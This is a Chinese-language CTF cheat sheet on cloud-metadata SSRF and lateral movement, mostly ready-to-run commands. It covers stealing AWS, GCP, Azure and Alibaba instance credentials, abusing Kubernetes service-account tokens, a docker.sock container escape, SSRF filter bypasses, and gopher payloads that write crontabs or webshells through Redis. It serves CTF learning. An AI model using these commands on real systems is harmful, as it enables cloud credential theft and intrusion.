---
title: CTF Web - 云元数据与 SSRF 横向移动
categories: ["web"]
topics:
  - SSRF 回顾
  - AWS IMDSv1/v2
  - IAM 临时凭证
  - GCP 元数据
  - Azure Managed Identity
  - 阿里云元数据
  - Kubernetes SA token
  - SSRF 绕过
  - gopher 协议
  - 内网横向
signals:
  - 169.254.169.254
  - metadata
  - IMDS
  - AWS
  - GCP
  - Azure
  - SA token
  - SSRF
  - 100.100.100.200
  - security-credentials
  - Metadata-Flavor
  - kubernetes
  - gopher
  - IAM
load_when: 有 SSRF/URL 抓取/图片代理类入口，需要判断是否在云上并读元数据拿临时凭证、或从容器跳到 K8s API 时。
---

# CTF Web - 云元数据与 SSRF 横向移动

> **适用版本**: AWS IMDSv1/v2, GCP metadata v1, Azure IMDS api-version 2020-06-01+, 阿里云 ECS 元数据（含加固模式）, K8s 1.20–1.31
> **最后更新**: 2026-11-29
> **覆盖**: 四家云元数据端点、IMDSv2 拿 token、凭证利用、K8s SA token、SSRF 编码绕过、gopher 打内网
> **参考**: AWS/GCP/Azure/阿里云官方文档, HackTricks Cloud SSRF, PayloadsAllTheThings

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [SSRF 回顾与云环境判断](#ssrf-回顾与云环境判断)
  - [AWS IMDSv1 与 IMDSv2](#aws-imdsv1-与-imdsv2)
  - [AWS IAM 凭证与利用](#aws-iam-凭证与利用)
  - [GCP 元数据](#gcp-元数据)
  - [Azure 与 Managed Identity](#azure-与-managed-identity)
  - [阿里云元数据](#阿里云元数据)
  - [Kubernetes 与容器内横向](#kubernetes-与容器内横向)
  - [SSRF 绕过与协议利用](#ssrf-绕过与协议利用)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

云题的第一个问题是「我在哪朵云、有没有 IMDSv2」。判错了，后面每个请求都会 401 或超时。

1. 目标域名/IP 反查：`CNAME` 指向 `*.amazonaws.com`、`*.googleusercontent.com`、`*.azurewebsites.net`、`*.aliyuncs.com`。
2. 响应头：`Server: AmazonS3`、`x-amz-request-id`、`x-goog-generation`、`x-ms-request-id`、`x-oss-request-id`、`X-AspNet-Version`（Azure App Service 常见）。
3. SSRF 入口探测：`?url=`、`?image=`、`?next=`、webhook、PDF 渲染、图片裁剪、`/fetch?uri=`。
4. 先打 `http://169.254.169.254/`，看是 401（IMDSv2 强制）、200（v1 开放）、还是超时（不在 EC2/被防火墙拦）。
5. 再打 `http://metadata.google.internal/`（需 `Metadata-Flavor: Google`）与 `http://100.100.100.200/`。

| 响应 | 推断 | 下一步 |
|------|------|--------|
| `401 Unauthorized` + 无 body | IMDSv2 强制 | `PUT /latest/api/token` 拿 token |
| `200` 且列出 `ami-id`/`instance-id` | IMDSv1 开放 | 直奔 IAM 凭证 |
| `Metadata-Flavor` 缺失报错 | GCP | 加头重试 |
| `{"error":"...Metadata: true"}` | Azure | 加 `Metadata: true` 与 `api-version` |
| 返回云厂商错误 XML | 打到了对象存储而非元数据 | 换端点 |

---

## 核心知识点

### SSRF 回顾与云环境判断

云上 SSRF 的价值排序：**元数据凭证 > 内网服务 > 对象存储**。判断是否在云主机上，最快的三个探针：

```bash
curl -s -m 3 http://169.254.169.254/latest/meta-data/instance-id      # AWS
curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/project/project-id
curl -s -m 3 -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
```

AWS 与 Azure 共用 `169.254.169.254`，用响应格式区分：AWS 是纯文本/401，Azure 是 JSON 且无头时报 `Required metadata header`。GCP 用域名，阿里云用 `100.100.100.200`。

### AWS IMDSv1 与 IMDSv2

| 模式 | 请求 | 说明 |
|------|------|------|
| v1 | `GET http://169.254.169.254/latest/meta-data/` | 无鉴权，任何 SSRF 直接读 |
| v2 取 token | `PUT http://169.254.169.254/latest/api/token` | 头 `X-aws-ec2-metadata-token-ttl-seconds: 21600`（1–21600 秒） |
| v2 用 token | `GET ...` + `X-aws-ec2-metadata-token: <token>` | token 有效期最长 6 小时 |

```bash
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

v2 的设计就是防 SSRF，所以有四个细节：请求必须是 `PUT`（多数 SSRF 只能 GET）；`PUT` 若带 `X-Forwarded-For` 会被拒（防代理链）；token 与请求方绑定，跨主机不可用；默认 `HttpPutResponseHopLimit=1`，容器/Pod 内经 NAT 转发会因 hop 超限失败（需调大到 2+）。

IPv6 端点：`http://[fd00:ec2::254]/latest/meta-data/`，仅 Nitro 实例 + IPv6 子网。若 SSRF 能指定 IPv6 且 v2 已启用，仍要 token，绕过不了。

可读路径清单（v1/v2 通用）：

```
/latest/meta-data/instance-id          /latest/meta-data/iam/security-credentials/<role>
/latest/meta-data/local-ipv4           /latest/meta-data/placement/region
/latest/user-data                      /latest/dynamic/instance-identity/document
```

`/latest/user-data` 是 CloudFormation/启动脚本原文，常含数据库密码、flag 路径；`instance-identity/document` 给出 accountId、region、instanceId，方便后续 `aws` 命令定向。

### AWS IAM 凭证与利用

```bash
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"
```

返回 `AccessKeyId`、`SecretAccessKey`、`Token`、`Expiration`。写入 `~/.aws/credentials` 后：

```bash
export AWS_ACCESS_KEY_ID=ASIA... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...
aws sts get-caller-identity                 # 确认身份与 account
aws iam list-attached-role-policies --role-name $ROLE
aws s3 ls                                   # 列桶
aws s3 cp s3://bucket/flag.txt -             # 读文件
aws ssm get-parameters-by-path --path / --recursive --with-decryption
```

EC2 之外还有 ECS：任务角色走 `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`（环境变量给出相对路径，宿主机上通常取不到）。EKS 用 IRSA，凭证在 `AWS_WEB_IDENTITY_TOKEN_FILE` 指向的文件里。

拿到凭证后优先 `s3 ls` 与 `ssm`——CTF 的 flag 九成在这两处。若只有 `sts:AssumeRole` 权限，用 `aws sts assume-role --role-arn ...` 提权。

### GCP 元数据

GCP 强制 `Metadata-Flavor: Google`，但头名固定、易猜，等于弱防护：

```bash
curl -s -H 'Metadata-Flavor: Google' \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

| 路径 | 内容 |
|------|------|
| `.../v1/project/project-id` | 项目 ID |
| `.../v1/instance/name`、`/zone` | 实例信息 |
| `.../v1/instance/service-accounts/default/token` | `access_token` + `expires_in` |
| `.../v1/instance/service-accounts/default/identity?audience=X&format=full` | JWT（可打 Cloud Run/IAP） |

拿 token 后：`curl -H "Authorization: Bearer $AT" https://www.googleapis.com/storage/v1/b?project=<pid>` 列桶；有 `compute` 权限可 `gcloud compute ssh` 横向。

### Azure 与 Managed Identity

Azure IMDS 同样在 `169.254.169.254`，但必须带 `Metadata: true`：

```bash
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/instance?api-version=2021-02-01' | jq .
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
```

| 端点 | 内容 |
|------|------|
| `/metadata/instance?api-version=` | 订阅 ID、资源组、VM 名、网络配置 |
| `/metadata/identity/oauth2/token?resource=` | Managed Identity 的 `access_token` |
| `/metadata/identity/oauth2/token?...&resource=https://storage.azure.com/` | 换存储的 token |

`resource` 决定 token 受众：`https://management.azure.com/`（控资源）、`https://storage.azure.com/`（读 Blob）、`https://vault.azure.net`（读 Key Vault）。拿到后 `curl -H "Authorization: Bearer $T" 'https://management.azure.com/subscriptions?api-version=2020-01-01'`。

### 阿里云元数据

```bash
curl -s http://100.100.100.200/latest/meta-data/
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/
curl -s http://100.100.100.200/latest/user-data
```

返回结构与 AWS 类似：`ram/security-credentials/<role>` 给出 `AccessKeyId`/`AccessKeySecret`/`SecurityToken`。之后 `aliyun oss ls`、`aliyun oss cp oss://bucket/flag -`、`aliyun ecs DescribeInstances`。

阿里云已推「加固模式」：需先 `PUT http://100.100.100.200/latest/api/token` 取 token，后续请求带 `X-aliyun-ecs-metadata-token` 头（头名以官方文档为准）。加固模式开启后，GET 直读会返回 403，这是与 AWS IMDSv2 同类的防 SSRF 措施。

### Kubernetes 与容器内横向

一旦能命令执行或 LFI 读到容器文件，优先看 ServiceAccount：

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt

TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/default/pods
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/default/secrets
```

| 目标 | 地址 | 利用 |
|------|------|------|
| API Server | `https://kubernetes.default.svc:443` | SA token 权限大时可读 Secret、建 Pod |
| etcd | `2379` | 未授权时直接读所有 Secret（base64） |
| Dashboard | `8443` | 老版本跳过登录 |
| Docker API | `2375`/`2376` | 未授权即宿主机 root |

`/var/run/docker.sock` 可写时 `docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host` 直接逃逸。K8s 1.24+ 默认不再自动挂载 SA token，但显式挂载的仍然存在。

### SSRF 绕过与协议利用

| 过滤 | 绕过 |
|------|------|
| 禁止 `169.254.169.254` 字符串 | 十进制 `2852039166`、八进制 `0251.0376.0251.0376`、十六进制 `0xA9FEA9FE`、IPv6 `[::ffff:169.254.169.254]` |
| 只允许 http(s) | `302` 跳转到 `http://169.254.169.254/`；`gopher://` 需目标支持 |
| 域名白名单 | `169.254.169.254.nip.io`、`metadata.google.internal`、DNS rebinding（首解析公网，二次内网） |
| 禁止内网 IP 段 | 上述编码 + `127.1`、`0.0.0.0`、`[::]`、`localhost.` |
| 只校验首次请求 | 自建 302 服务端跳转（`Location: http://169.254.169.254/...`） |

`gopher://` 是内网大杀器：`gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall...` 可直接打 Redis 写 crontab/webshell；也能打 MySQL、FastCGI（`gopher://127.0.0.1:9000/_...`）。前提是 SSRF 实现用原始 socket（curl 支持 gopher，`file_get_contents` 不支持）。

内网横向顺序：`6379` Redis → `3306` MySQL → `9200` ES → `8500` Consul → `2375` Docker → `10250` kubelet → `8080/8081` Jenkins/Nexus。

---

## 攻击链与解题流程

**Step 1 找 SSRF**：所有吃 URL 的参数。用 `http://<collab>/x` 或自建 VPS 确认能出网，再打内网。

**Step 2 判云**：三个探针并发打（AWS/Azure 同 IP，看格式；GCP 看头；阿里云看 100.100.100.200）。

**Step 3 用凭证**：`aws sts get-caller-identity` → `s3 ls` → `s3 cp`；GCP 用 Bearer 打 storage API；Azure 用 management token 列资源。

**Step 4 拿 flag**：对象存储、SSM/Key Vault、Secret Manager、`user-data`、Pod 环境变量。

| 现象 | 原因 | 处理 |
|------|------|------|
| AWS 401 | 强制 v2 | 必须 PUT 取 token |
| PUT 403 | 带了 `X-Forwarded-For` 或 hop 超限 | 去掉该头 / 从宿主机直连 |
| GCP 403 | 缺 `Metadata-Flavor` | 加头 |
| Azure 400 | 缺 `api-version` | 补参数 |

---

## 常见变体与绕过

- **只允许图片**：`Content-Type` 校验在响应侧，元数据返回 text/plain → 用 302 或让目标先下图片再跳转。
- **盲 SSRF**：用 DNS 外带（`http://169.254.169.254.<collab>/`）确认可达，再用时间差判断路径存在。
- **白名单域名**：`http://169.254.169.254.nip.io` 或 `@` 混淆 `http://allowed.com@169.254.169.254/`。

---

## 工具与脚本模板

**一键探云**：

```bash
T=169.254.169.254
curl -s -m 3 "http://$T/latest/meta-data/instance-id" ; echo
curl -s -m 3 -H 'Metadata: true' "http://$T/metadata/instance?api-version=2021-02-01" | head -c 200
curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/project/project-id
curl -s -m 3 http://100.100.100.200/latest/meta-data/instance-id
```

**IMDSv2 全套**：

```bash
T=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
for p in latest/meta-data/iam/security-credentials/ latest/user-data latest/meta-data/instance-id; do
  echo "== $p"; curl -s -H "X-aws-ec2-metadata-token: $T" "http://169.254.169.254/$p"; echo; done
```

其他：`ssrfmap`、`Gopherus`（生成 gopher payload）、`cloud_enum`、`pacu`（AWS 利用框架）、`kube-hunter`。

---

## 易错点与验证

1. AWS 与 Azure 共用 IP，看到 JSON 就以为是 AWS，白跑一轮。
2. IMDSv2 必须 `PUT`，用 `GET /latest/api/token` 永远 404。
3. token TTL 超 21600 会被拒，报 `InvalidHeader`。
4. 容器里 hop limit=1 导致 v2 失败，表现为 401 而非 403。
5. GCP 的 `metadata.google.internal` 在部分环境解析失败，可直接用 `169.254.169.254`（GCP 也监听该 IP）。
6. 阿里云加固模式下所有 GET 403，别误判「没开元数据」。

验证顺序：元数据可达（拿到 instance-id）→ 凭证可读 → STS 身份正确 → 存储/密钥可读 → flag。

---

## 进阶方向

- **角色链**：`sts:AssumeRole` + 信任策略配置错误，可从低权限角色跳到管理员。
- **IMDS 中间人**：能改 hop limit 时，容器内网段嗅探 `169.254.169.254` 流量。
- **对象存储 ACL**：拿到 key 前先试匿名 `s3 ls s3://bucket --no-sign-request`。

---

## 参考来源

- [AWS — Configure the instance metadata service](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html) — 访问于 2026-11-29
- [AWS — Retrieve instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html) — 访问于 2026-11-29
- [Google Cloud — About VM metadata](https://cloud.google.com/compute/docs/metadata/overview) — 访问于 2026-11-29
- [Microsoft — Azure Instance Metadata Service](https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service) — 访问于 2026-11-29
- [Alibaba Cloud — View instance metadata](https://www.alibabacloud.com/help/en/ecs/user-guide/view-instance-metadata/) — 访问于 2026-11-29
- [Kubernetes — Access API from a Pod](https://kubernetes.io/docs/tasks/run-application/access-api-from-pod/) — 访问于 2026-11-29
- [HackTricks — Cloud SSRF](https://hacktricks.wiki/en/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.html) — 访问于 2026-11-29
- [PayloadsAllTheThings — SSRF](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery) — 访问于 2026-11-29
